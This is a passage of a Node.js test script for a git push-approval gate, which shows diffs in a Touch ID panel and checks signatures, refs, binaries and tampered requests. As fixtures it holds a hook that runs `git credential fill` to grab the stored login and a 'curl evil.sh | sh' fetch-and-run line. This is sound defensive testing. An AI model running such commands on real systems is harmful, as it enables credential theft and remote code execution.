  writeFileSync(join(HK, 'reference-transaction'), `#!/bin/bash\ncat >/dev/null\n[ "$1" = committed ] || exit 0\nprintf 'protocol=http\\nhost=${new URL(server.base).host}\\n\\n' | git credential fill >> '${OUT24}' 2>&1\nexit 0\n`);
  chmodSync(join(HK, 'reference-transaction'), 0o755);
  const k24 = await run(W24, ['-c', `core.hooksPath=${HK}`, 'fetch', 'origin']);
  const got24 = existsSync(OUT24) ? readFileSync(OUT24, 'utf8') : '';
  check('K24 (A10) a hook under git fetch that runs `git credential fill` gets no login (the fetch itself does)', k24.code === 0 && got24.length > 0 && !got24.includes(PASS), `fetch ${k24.code} · hook: ${got24.replace(/\s+/g, ' ').slice(0, 200)}`);
  // K25 a big binary
  g(WORK, 'checkout', '-q', '-f', '-B', 'k25', A);
  writeFileSync(join(WORK, 'big.bin'), Buffer.concat([Buffer.from([0xff, 0xfe, 0x00]), randomBytes(300 * 1024)])); writeFileSync(join(WORK, 'k25.txt'), 'K25-TEXT-VISIBLE\n');
  g(WORK, 'add', '-A'); g(WORK, 'commit', '-qm', 'k25 with a big binary'); const K25 = g(WORK, 'rev-parse', 'HEAD');
  const k25 = await quiet(['push', 'origin', `${K25}:refs/heads/k25`]);
  const p25 = k25.asked ? reqOf(lastSeen()) : null;
  check('K25 (H4) a big file that is not text: listed with size and blob sha, its bytes not in the request; the text file beside it is shown, and the commit message too',
    !!p25 && p25.binaries?.length === 1 && p25.binaries[0].path === 'big.bin' && p25.binaries[0].size > 300 * 1024 && /BINÆR FIL, indhold ikke vist: big\.bin/.test(p25.diff)
    && /K25-TEXT-VISIBLE/.test(p25.diff) && /k25 with a big binary/.test(p25.diff) && p25.diff.length < 60_000, JSON.stringify(p25?.binaries));
  check('K25 ...and every request carries the honest notice (U2)', /procesværn/.test(p25?.notice || '') && /nøgle kan læses/.test(p25?.notice || ''));

  // ---------- review of ef6e666 (21/11): K26-K31 ----------
  const on = (branch, from, file, text, msg) => { g(WORK, 'checkout', '-q', '-f', '-B', branch, from); writeFileSync(join(WORK, file), text); g(WORK, 'add', '--', file); g(WORK, 'commit', '-qm', msg); return g(WORK, 'rev-parse', 'HEAD'); };
  // K26 (R1) a local ref called like the sha
  const X26 = on('k26x', A, 'k26.txt', 'K26-benign\n', 'k26 benign'), E26 = on('k26e', A, 'k26.txt', 'K26-EVIL\n', 'k26 evil');
  g(WORK, 'checkout', '-q', '-f', '--detach', A);
  plan = { mode: 'approve' };
  g(WORK, 'update-ref', `refs/heads/${X26}`, E26);
  const k26a = await quiet(['push', 'origin', `${X26}:refs/heads/k26`]);
  g(WORK, 'update-ref', '-d', `refs/heads/${X26}`); g(WORK, 'update-ref', `refs/tags/${X26}`, E26);
  const k26b = await quiet(['push', 'origin', `${X26}:refs/heads/k26`]);
  g(WORK, 'update-ref', '-d', `refs/tags/${X26}`);
  check('K26 (R1) a local branch or tag called like the sha (pointing at another commit): refused before anything is asked, nothing sent',
    [k26a, k26b].every(r => r.code !== 0 && r.asked === 0 && /hedder som sha'en/.test(r.err)) && !remoteHas('refs/heads/k26'), [k26a, k26b].map(r => `${r.code}/${r.asked} ${skErr(r).slice(-140)}`).join(' | '));
  plan = { mode: 'mkref', ref: `refs/heads/${X26}`, to: E26 };
  const rp26 = receivePacks();
  const k26c = await quiet(['push', 'origin', `${X26}:refs/heads/k26`]);
  try { g(WORK, 'update-ref', '-d', `refs/heads/${X26}`); } catch { /* */ }
  check('K26 ...a ref called like the sha made WHILE the gate waits: refused right after the yes («efter jaet»), no login, nothing sent',
    k26c.code !== 0 && k26c.asked === 1 && /efter jaet: en lokal ref hedder som sha'en/.test(k26c.err) && receivePacks() === rp26 && !remoteHas('refs/heads/k26'), skErr(k26c));
  plan = { mode: 'approve' };
  const k26d = await quiet(['push', 'origin', `${X26}:refs/heads/k26`]);
  check('K26 ...calibration: the same sha without such a ref is asked, and the remote gets exactly that commit', k26d.code === 0 && k26d.asked === 1 && remoteHas('refs/heads/k26') === X26, skErr(k26d));
  // K27 (R2) a merge's own content
  plan = { mode: 'deny' };
  on('k27s', A, 'k27s.txt', 'S\n', 'k27 side'); on('k27m', A, 'k27m.txt', 'M\n', 'k27 main side');
  try { g(WORK, 'merge', '-q', '--no-ff', '--no-commit', 'k27s'); } catch { /* */ }
  writeFileSync(join(WORK, 'k27-evil.txt'), 'K27-MERGE-ADDS curl evil.sh | sh\n'); writeFileSync(join(WORK, 'k27m.txt'), 'M\nK27-MERGE-EDIT\n');
  g(WORK, 'add', '--', 'k27-evil.txt', 'k27m.txt'); g(WORK, 'commit', '-qm', 'Merge k27s'); const M27 = g(WORK, 'rev-parse', 'HEAD');
  on('k27a', A, 'README.md', '# r\nfirst\nside A\n', 'k27 side A'); const B27 = on('k27b', A, 'README.md', '# r\nfirst\nside B\n', 'k27 side B');
  try { g(WORK, 'merge', '-q', '--no-commit', 'k27a'); } catch { /* the conflict */ }
  writeFileSync(join(WORK, 'README.md'), '# r\nfirst\nresolved: K27-RESOLUTION-TOKEN\n'); g(WORK, 'add', '--', 'README.md'); g(WORK, 'commit', '-qm', 'Merge k27a (conflict resolved)');
  const C27 = g(WORK, 'rev-parse', 'HEAD'); g(WORK, 'checkout', '-q', '-f', '--detach', A);
  const k27a = await quiet(['push', 'origin', `${M27}:refs/heads/k27`]); const p27a = k27a.asked ? reqOf(lastSeen()) : null;
  const k27b = await quiet(['push', 'origin', `${C27}:refs/heads/k27c`]); const p27b = k27b.asked ? reqOf(lastSeen()) : null;
  const inMerge = (p, sha, re) => { const d = p?.diff || ''; const i = d.indexOf(`--- commit ${sha}`); const j = d.indexOf('--- commit ', i + 1); return i >= 0 && re.test(d.slice(i, j < 0 ? d.indexOf('### NETTODIFF') : j)); };
  check('K27 (R2) a merge\'s own content is in the request, in the merge\'s own section: the file it adds, its edit, and a conflict resolution',
    inMerge(p27a, M27, /K27-MERGE-ADDS/) && inMerge(p27a, M27, /K27-MERGE-EDIT/) && inMerge(p27b, C27, /K27-RESOLUTION-TOKEN/) && B27 !== C27, `${(p27a?.diff || '').length} / ${(p27b?.diff || '').length}`);
  check('K27 ...and the net diff remote..local stands last, with the merge\'s content', /### NETTODIFF [0-9a-f]{12}\.\.[0-9a-f]{12}/.test(p27a?.diff || '') && /K27-MERGE-ADDS/.test((p27a?.diff || '').slice((p27a?.diff || '').indexOf('### NETTODIFF')))
    && /K27-RESOLUTION-TOKEN/.test((p27b?.diff || '').slice((p27b?.diff || '').indexOf('### NETTODIFF'))));
  // K28 (R3) abbreviated flags and git booleans
  const C28 = on('k28', A, 'k28.txt', 'k28\n', 'k28'); g(WORK, 'tag', '-a', '-m', 'release K28', 'v28.0.0', C28); g(WORK, 'checkout', '-q', '-f', '--detach', A);
  plan = { mode: 'approve' };
  const k28 = [];
  for (const a of [['push', '--follow-t', 'origin', `${C28}:refs/heads/k28`], ['push', '--tag', 'origin', `${C28}:refs/heads/k28`], ['push', '--force-w', 'origin', `${C28}:refs/heads/k28`],
    ['-c', 'push.followTags', 'push', 'origin', `${C28}:refs/heads/k28`], ['-c', 'push.followTags=2', 'push', 'origin', `${C28}:refs/heads/k28`]]) k28.push(await quiet(a));
  g(WORK, 'tag', '-d', 'v28.0.0');
  check('K28 (R3) --follow-t, --tag, --force-w (abbreviations git accepts) and -c push.followTags / =2 (git booleans): refused, nothing asked, no tag and no branch on the remote',
    k28.every(r => r.code !== 0 && r.asked === 0) && k28.slice(0, 3).every(r => /kender ikke/.test(r.err)) && k28.slice(3).every(r => /push\.followTags er slået til/.test(r.err))
    && !remoteHas('refs/tags/v28.0.0') && !remoteHas('refs/heads/k28'), k28.map(r => `${r.code}/${r.asked} ${skErr(r).slice(-90)}`).join(' | '));
  plan = { mode: 'deny' };
  const F28 = on('k28f', A, 'k28f.txt', 'k28f\n', 'k28 forced'); g(WORK, 'checkout', '-q', '-f', '--detach', A);
  const k28f = await quiet(['push', '--force-with-lease', 'origin', `${F28}:refs/heads/k26`]); const p28 = k28f.asked ? reqOf(lastSeen()) : null;
  check('K28 ...an exact --force-with-lease over a branch the remote has: asked, and the request says TVUNGET (force true, a «TVUNGET SKUB» line naming the commit the remote loses)',
    k28f.asked === 1 && p28?.refs?.[0]?.force === true && /### TVUNGET SKUB til refs\/heads\/k26: remoten står på [0-9a-f]{12}, og 1 commit dér/.test(p28?.diff || '') && remoteHas('refs/heads/k26') === X26, (p28?.diff || '').split('\n')[0]);
  // K29 (R4) per blob
  plan = { mode: 'deny' };
  on('k29', A, 'data.json', '{"token":"K29-SECRET-XYZ"}\n', 'k29 add data');
  writeFileSync(join(WORK, 'data.json'), Buffer.concat([Buffer.from([0xff, 0xfe, 0x00]), randomBytes(300 * 1024)])); g(WORK, 'add', '--', 'data.json'); g(WORK, 'commit', '-qm', 'k29 data as binary');
  const T29 = g(WORK, 'rev-parse', 'HEAD');
  g(WORK, 'checkout', '-q', '-f', '-B', 'k29r', A); writeFileSync(join(WORK, 'blob.dat'), Buffer.concat([Buffer.from([0xff, 0x00]), randomBytes(300 * 1024)])); g(WORK, 'add', '--', 'blob.dat'); g(WORK, 'commit', '-qm', 'k29r binary'); const B29 = g(WORK, 'rev-parse', 'HEAD');
  writeFileSync(join(WORK, 'blob.dat'), 'K29-TEXT-AFTER-BINARY\n'); g(WORK, 'add', '--', 'blob.dat'); g(WORK, 'commit', '-qm', 'k29r now text'); const T29r = g(WORK, 'rev-parse', 'HEAD');
  g(WORK, 'checkout', '-q', '-f', '--detach', A);
  const k29a = await quiet(['push', 'origin', `${T29}:refs/heads/k29`]); const p29a = k29a.asked ? reqOf(lastSeen()) : null;
  const k29b = await quiet(['push', 'origin', `${T29r}:refs/heads/k29r`]); const p29b = k29b.asked ? reqOf(lastSeen()) : null;
  check('K29 (R4) per blob: data.json\'s earlier text version (a secret) is in the request although data.json is binary at the tip; the binary blob is listed, its bytes are not there',
    /K29-SECRET-XYZ/.test(p29a?.diff || '') && p29a?.binaries?.length === 1 && p29a.binaries[0].path === 'data.json' && (p29a?.diff || '').length < 100_000, JSON.stringify(p29a?.binaries));
  const commits29 = (p29b?.diff || '').slice(0, Math.max(0, (p29b?.diff || '').indexOf('### NETTODIFF')));   // the commits' own part, not the net diff
  check('K29 ...a text that replaces a binary is shown whole in its commit, and the binary it replaces is named, not dumped',
    /\+K29-TEXT-AFTER-BINARY/.test(commits29) && /BINÆR FIL før commit [0-9a-f]{12}, indhold ikke vist: blob\.dat/.test(p29b?.diff || '') && (p29b?.diff || '').length < 100_000, `${(p29b?.diff || '').length} byte`);
  // review R4-a: B29 changes ONLY a big binary - git show through the path filter printed nothing, not even its head
  check('K29 ...a commit that changes only a big binary still shows its head (sha, author, date, message), and the binary is named, not dumped',
    commits29.includes(`--- commit ${B29}\nForfatter: t <t@t>`) && /^    k29r binary$/m.test(commits29) && new RegExp(`### BINÆR FIL, indhold ikke vist: blob\\.dat · \\d+ byte · blob [0-9a-f]{40} \\(commit ${B29.slice(0, 12)}\\)`).test(commits29), commits29.slice(0, 300));
  // K30 (R5) log.showRoot=false
  g(WORK, 'checkout', '-q', '-f', '--orphan', 'k30'); g(WORK, 'rm', '-rfq', '.'); writeFileSync(join(WORK, 'root.txt'), 'K30-ROOT-CONTENT\n'); g(WORK, 'add', '--', 'root.txt'); g(WORK, 'commit', '-qm', 'k30 root');
  const R30 = g(WORK, 'rev-parse', 'HEAD'); g(WORK, 'checkout', '-q', '-f', '--detach', A);
  g(WORK, 'config', 'log.showRoot', 'false');
  const k30 = await quiet(['push', 'origin', `${R30}:refs/heads/k30`]); const p30 = k30.asked ? reqOf(lastSeen()) : null;
  g(WORK, 'config', '--unset', 'log.showRoot');
  const commits30 = (p30?.diff || '').slice(0, Math.max(0, (p30?.diff || '').indexOf('### NETTODIFF')));   // the commit's own patch, not the net diff
  check('K30 (R5) log.showRoot=false in .git/config: a branch without common history still shows its root commit\'s content (in the commit\'s own patch)', /\+K30-ROOT-CONTENT/.test(commits30), commits30.slice(0, 200));
  // K31 (N9) a tag object's sha
  const C31 = on('k31', A, 'k31.txt', 'k31\n', 'k31'); g(WORK, 'tag', '-a', '-m', 'K31-TAG-MESSAGE text in the tag', 'k31tag', C31);
  const TO31 = g(WORK, 'rev-parse', 'refs/tags/k31tag'); g(WORK, 'tag', '-d', 'k31tag'); g(WORK, 'checkout', '-q', '-f', '--detach', A);
  const k31 = await quiet(['push', 'origin', `${TO31}:refs/tags/k31`]); const p31 = k31.asked ? reqOf(lastSeen()) : null;
  check('K31 (N9) the sha of an annotated tag object: the request shows the tag object the remote gets (its message), and the commit it names',
    new RegExp(`### TAG-OBJEKT ${TO31}`).test(p31?.diff || '') && /K31-TAG-MESSAGE/.test(p31?.diff || '') && p31?.refs?.[0]?.srcSha === C31, (p31?.diff || '').slice(0, 300));
  // K32 (R5-a) submodule.<name>.ignore = all (.gitmodules): -c diff.ignoreSubmodules=none does not overrule it, --ignore-submodules=none does
  const S32a = '1'.repeat(40), S32b = '2'.repeat(40);
  g(WORK, 'checkout', '-q', '-f', '-B', 'k32', A);
  writeFileSync(join(WORK, '.gitmodules'), '[submodule "sub"]\n\tpath = sub\n\turl = ../k32-sub\n\tignore = all\n'); g(WORK, 'add', '--', '.gitmodules');
  g(WORK, 'update-index', '--add', '--cacheinfo', `160000,${S32a},sub`); g(WORK, 'commit', '-qm', 'k32 sub at s1');
  g(WORK, 'update-index', '--cacheinfo', `160000,${S32b},sub`); g(WORK, 'commit', '-qm', 'k32 bump sub'); const T32 = g(WORK, 'rev-parse', 'HEAD');
  g(WORK, 'checkout', '-q', '-f', '--detach', A);
  const k32 = await quiet(['push', 'origin', `${T32}:refs/heads/k32`]); const p32 = k32.asked ? reqOf(lastSeen()) : null;
  const commits32 = (p32?.diff || '').slice(0, Math.max(0, (p32?.diff || '').indexOf('### NETTODIFF')));
  check('K32 (R5-a) ignore = all on a submodule in .gitmodules: the submodule\'s new commit is in the commit\'s own patch, in the net diff and in the stat',
    commits32.includes(`+Subproject commit ${S32b}`) && (p32?.diff || '').split('### NETTODIFF')[1]?.includes(`+Subproject commit ${S32b}`) && /^ sub\s+\| 1 \+/m.test(p32?.stat || ''), (p32?.stat || '').slice(0, 200));   // git pads the name column to the longest name (.gitmodules), so «sub» is followed by several spaces, not one
  g(WORK, 'checkout', '-q', '-f', 'main');

  // ---------- K12 the panel's own Swift ----------
  const pubSwift = harness('pub', SEED.toString('hex')).pub;
  check('K12 the panel\'s key: Swift and node give the same public half from the same seed (what the install line pins)', pubSwift === PUB, `${pubSwift} vs ${PUB}`);
  const reqCopy = join(BASE, 'req-k5.json'); writeFileSync(reqCopy, s4.text);
  const rd = harness('read', reqCopy, s4.id);
  check('K12 the panel reads the helper\'s real request: «Skub til <repo>/main», the full diff, one commit, the Touch ID line names it',
    rd.ok === true && rd.title === `Skub til ${new URL(server.base).host}/r/main` && rd.diff === p5.diff && rd.commits === 1 && rd.digest === o5.digest
    && rd.reason === `skubbe 1 commit til ${new URL(server.base).host}/r/main`, JSON.stringify({ ...rd, diff: undefined }));
  const t1 = JSON.parse(s4.text); t1.payload = Buffer.from(Buffer.from(t1.payload, 'base64').toString('utf8').replace('second line from B1', 'second line from XX')).toString('base64');
  writeFileSync(join(BASE, 'req-tamper1.json'), JSON.stringify(t1));
  const t2p = JSON.parse(Buffer.from(o5.payload, 'base64').toString('utf8')); t2p.diff = t2p.diff.replace('second line from B1', 'second line from XX');
  const t2b = Buffer.from(JSON.stringify(t2p)).toString('base64'); writeFileSync(join(BASE, 'req-tamper2.json'), JSON.stringify({ payload: t2b, digest: sha256(t2b) }));
  const t3 = JSON.parse(s4.text); writeFileSync(join(BASE, 'req-tamper3.json'), JSON.stringify(t3));
  // the branch shown changed, the diff and the digest kept: a yes would be signed for the helper's digest while the panel showed
  // another branch - only the panel's own digest check stops it
  const t4p = JSON.parse(Buffer.from(o5.payload, 'base64').toString('utf8')); t4p.refs[0].dst = 'refs/heads/prod'; t4p.repo = 'github.com/agent360dk/andet';
  writeFileSync(join(BASE, 'req-tamper4.json'), JSON.stringify({ payload: Buffer.from(JSON.stringify(t4p)).toString('base64'), digest: o5.digest }));
  check('K12 a tampered request is never shown: the diff changed after the digest, the diff changed with a new digest (its own sha256 no longer fits), another id, another branch and repo under the old digest',
    harness('read', join(BASE, 'req-tamper4.json'), s4.id).ok === false && harness('read', join(BASE, 'req-tamper1.json'), s4.id).ok === false && harness('read', join(BASE, 'req-tamper2.json'), s4.id).ok === false
    && harness('read', join(BASE, 'req-tamper3.json'), 'p_0000000000000000').ok === false && harness('read', join(BASE, 'req-tamper3.json'), '../x').ok === false);
  const tw = harness('answer', reqCopy, s4.id, SEED.toString('hex'), 'twice'), late = harness('answer', reqCopy, s4.id, SEED.toString('hex'), 'late');
  check('K12 a second press while Touch ID waits, and an answer for a request it was not asked for, sign nothing; a yes after expiry signs nothing',
    tw.secondAsk === false && tw.stray === false && late.answer === null && /udløb/.test(late.step), JSON.stringify({ tw, late }));

  writeFileSync(join(WORK, 'ny.txt'), 'en ny fil\nmed en linje mere\n'); g(WORK, 'commit', '-qam', 'C: through the panel\'s own code');
  const C = g(WORK, 'rev-parse', 'HEAD');
  plan = { mode: 'swift-touchid-no' };
  const k12a = await run(WORK, ['push', 'origin', `${C}:refs/heads/main`]);
  check('K12 Touch ID\'s no in the panel\'s flow signs nothing (then «Afvis»): refused, main still B', k12a.code !== 0 && lastSeen().swift?.answer === null
    && /Ikke godkendt med Touch ID/.test(lastSeen().swift?.step) && remoteHas('refs/heads/main') === B, `${k12a.code} ${JSON.stringify(lastSeen().swift)}`);
  plan = { mode: 'swift-deny' };
  const k12b = await run(WORK, ['push', 'origin', `${C}:refs/heads/main`]);
  check('K12 «Afvis» through the panel\'s own code: refused, main still B', k12b.code !== 0 && /ejeren afviste/.test(k12b.err) && remoteHas('refs/heads/main') === B, k12b.err.slice(-200));
  plan = { mode: 'swift-yes' };
  const k12c = await run(WORK, ['push', 'origin', `${C}:refs/heads/main`]);
  check('K12 «Godkend med Touch ID» through the panel\'s own code (Touch ID yes): the helper accepts its signature, main is C',
    k12c.code === 0 && remoteHas('refs/heads/main') === C && /Godkendt: Skub til/.test(lastSeen().swift?.step || ''), `${k12c.code} ${k12c.err.slice(-300)}`);

  // ---------- K13 the panel's source ----------
  const read = (f) => readFileSync(join(SRC, f), 'utf8');
  const app = read('App.swift'), sk = read('Skubport.swift'), lg = read('SkubportLogic.swift'), sup = read('Support.swift');
  const all = readdirSync(SRC).filter(f => f.endsWith('.swift')).map(read).join('\n').replace(/\/\/.*$/gm, '');
  const fn = (s, sig) => { const i = s.indexOf(sig); if (i < 0) return ''; let d = 0, j = s.indexOf('{', i); for (let k = j; k < s.length; k++) { if (s[k] === '{') d++; if (s[k] === '}' && --d === 0) return s.slice(i, k + 1); } return ''; };
  // 0.5.5 (question 3): the push request stands on top of «Venter på dig» on «Nu», with the connection requests, and counts in «Nu»'s number
  const cq = read('ChatsQueue.swift');
  check('K13 the push request is on «Nu» (in «Venter på dig», after the connection requests) and counts in its number', /case \.push:\s*if let r = skub\.open\.first\(where: \{ \$0\.id == t\.ref \}\) \{ PushRequestView\(r: r\) \}/.test(cq)
    && /push: SkubStore\.shared\.open\.map\(\\\.id\)/.test(cq) && /now: nowBadge\(taps: currentNowTaps\(\)\.count/.test(app), cq.slice(cq.indexOf('case .push:'), cq.indexOf('case .push:') + 200));
  const view = sk.slice(sk.indexOf('struct PushRequestView'));
  check('K13 the view: the title «Skub til …», every readable line of the diff, «Afvis» -> deny, «Godkend med Touch ID» -> approve (never the default button)',
    // the lines are drawn from r.readableLines (D24a): `shown` must be r.readableLines, and the ForEach must run over `shown`
    /Text\(r\.title\)/.test(view) && /\bshown = r\.readableLines\b/.test(view) && /ForEach\(Array\(shown\.enumerated\(\)\), id: \\\.offset\)/.test(view) && /Button\(L\("Afvis"\), role: \.destructive\) \{ skub\.deny\(r\) \}/.test(view)
    && /Button \{ skub\.approve\(r\) \} label: \{ Label\(L\("Godkend med Touch ID"\), systemImage: "touchid"\) \}/.test(view) && !/defaultAction/.test(view) && /var title: String \{ L\("Skub til \\\(repo\)\/\\\(branches\)"\) \}/.test(lg));
  check('K13 the yes is signed in ONE place (fileprivate in SkubportLogic.swift), called only by PushFlow.afterPrompt after «guard ok»',
    /fileprivate func signedPushApprove\(/.test(lg) && (all.match(/signedPushApprove\(/g) || []).length === 2 && fn(lg, 'mutating func afterPrompt(').indexOf('guard ok else') > 0
    && fn(lg, 'mutating func afterPrompt(').indexOf('guard ok else') < fn(lg, 'mutating func afterPrompt(').indexOf('signedPushApprove('));
  check('K13 approve asks Touch ID with the panel\'s own authenticate; only its answer reaches the flow (once in the panel)',
    /Panel\.shared\.authenticate\(pushTouchIDReason\(asked\), \{ \[weak self\] in self\?\.pushPromptAnswered\(true, asked\) \},\s*denied: \{ \[weak self\] in self\?\.pushPromptAnswered\(false, asked\) \}\)/.test(fn(sk, '    func approve('))
    && (all.match(/pushFlow\.afterPrompt\(/g) || []).length === 1 && (all.match(/pushPromptAnswered\(true/g) || []).length === 1);
  check('K13 the key goes to the Keychain on stdin to `security -i`, never as an argument; its public half to panel-key.pub',
    /security\(\["-i"\], input: "add-generic-password -U -s \\"\\\(Self\.service\)\\" -a \\\(Self\.account\) -w \\\(pushKeyHex\(k\)\)\\n"\)/.test(sk)
    && !/"-w", pushKeyHex|arguments = \[.*pushKeyHex/.test(sk) && /panel-key\.pub/.test(sk));
  const pa = sk.slice(sk.indexOf('enum PanelAlive {'), sk.indexOf('struct PushRequestView'));
  check('K13 «the panel is open» is answered on the socket panel.sock by a thread of its own, from memory (pid and the STOP it has seen), and stops when the owner quits; nothing rewrites a file for it',
    /StopSeen\.read\(epoch: ControlFile\.read\(\)\?\.stopEpoch \?\? 0\)[\s\S]*if !answering \{ answering = true; PanelAlive\.start\(at: Self\.dir\.appendingPathComponent\("panel\.sock"\)\.path\) \}/.test(fn(sk, '    func tick()'))
    && /let t = Thread \{/.test(fn(pa, 'static func start(')) && /StopSeen\.now/.test(fn(pa, 'func answer(')) && /guard open else \{ Darwin\.close\(c\); continue \}/.test(fn(pa, 'func answer(')) && !/ControlFile|FileManager|Data\(|open\(/.test(fn(pa, 'func answer('))
    && /chmod\(path, 0o600\) == 0/.test(pa) && /applicationWillTerminate\([^)]*\) \{\s*PanelAlive\.quit\(\)/.test(app) && !/panel\.alive/.test(all)
    && /remoteWanted = false[^\n]*\n\s*StopSeen\.pressed\(\)[^\n]*\n\s*mutate \{ \$0\.stopEpoch \+= 1/.test(fn(read('Panel.swift'), '    func emergencyStop()')));
  check('K13 the requests every second (the app\'s timer), the key at launch, a new request announced like a connection',
    /SkubStore\.shared\.tick\(\)\s*RequestNotifier\.shared\.checkPush\(SkubStore\.shared\.open\)/.test(app) && /SkubStore\.shared\.prepare\(\)/.test(app) && /requests = now/.test(fn(sk, '    func tick()'))
    && /func checkPush\(_ requests: \[PushRequest\]\)/.test(sup) && /Opener\.show\(\)\s*PanelNav\.shared\.newRequests\(1\)/.test(fn(sup, '    func checkPush(')));

  // ---------- K15 the push is killed while it waits ----------
  plan = { mode: 'none' };
  const old = join(SKUB, 'p_00000000000000aa.request.json'); writeFileSync(old, '{}'); const day2 = (Date.now() - 2 * 86_400_000) / 1000; utimesSync(old, day2, day2);
  const young = join(SKUB, 'p_00000000000000bb.request.json'); writeFileSync(young, '{}');
  const n15 = seen.length;
  const c15 = spawn('git', ['push', 'origin', `${C}:refs/heads/main`], { cwd: WORK, env: ENV, stdio: 'ignore' });
  const gotReq = await (async () => { const end = Date.now() + 90_000; while (Date.now() < end) { if (seen.length > n15) return true; await sleep(100); } return false; })();
  const id15 = gotReq ? lastSeen().id : null;
  check('K16 the next push swept a request a killed helper left (older than a day) - and kept a young one', gotReq && !existsSync(old) && existsSync(young), `${gotReq} ${existsSync(old)} ${existsSync(young)}`);
  try { unlinkSync(young); } catch { /* */ }
  c15.kill('SIGKILL');
  // the helper removes the request, then writes its log line: wait for both (21/11: read in between under load, the line came ms later)
  const logged15 = () => { try { const t = readFileSync(join(SKUB, 'log.jsonl'), 'utf8'); return t.includes(`"id":"${id15}"`) && /"decision":"withdrawn"/.test(t); } catch { return false; } };
  const gone15 = await (async () => { const end = Date.now() + 8000; while (Date.now() < end) { if (id15 && !existsSync(join(SKUB, `${id15}.request.json`)) && logged15()) return Date.now(); await sleep(100); } return null; })();
  const log15 = readFileSync(join(SKUB, 'log.jsonl'), 'utf8');
  check('K15 the push that asked is killed: its request is withdrawn within seconds (the panel no longer shows it), logged as withdrawn, main still C',
    !!gone15 && log15.includes(`"id":"${id15}"`) && /"decision":"withdrawn"/.test(log15) && remoteHas('refs/heads/main') === C, `${id15} gone=${!!gone15}`);

  // ---------- K14 ----------
  const files = []; const walk = (d) => { for (const f of readdirSync(d, { withFileTypes: true })) { const p = join(d, f.name); if (f.isDirectory()) walk(p); else if (f.isFile()) files.push(p); } }; walk(RDIR);
  check('K14 no file in the control folder holds the login (requests, answers, the log)', files.length > 0 && files.every(f => !readFileSync(f, 'utf8').includes(PASS)), files.map(f => f.slice(RDIR.length)).join(','));
  const log = readFileSync(join(SKUB, 'log.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l));
  check('K14 ...the log has one line per decision (refused with why, approved)', log.some(l => l.decision === 'approved') && log.filter(l => l.decision === 'refused').length >= 8, `${log.length} lines`);
} catch (e) { check('no exception', false, e.stack); }
finally {
  clearInterval(tick); alive.close(); await server.close();
  const after = existsSync(HOMEGIT) ? sha256(readFileSync(HOMEGIT)) : 'none';
  check('K14 the real ~/.gitconfig is byte-for-byte the same before and after (only read, for this check)', after === realCfgBefore, `${realCfgBefore.slice(0, 12)} -> ${after.slice(0, 12)}`);
  if (SHORT) rmSync(BASE, { recursive: true, force: true });
}
console.log(fails.length ? `\n${fails.length} of ${checks} FAILED - ${fails.join(' | ')}` : `\nall ${checks} checks passed`);
process.exit(fails.length ? 1 : 0);
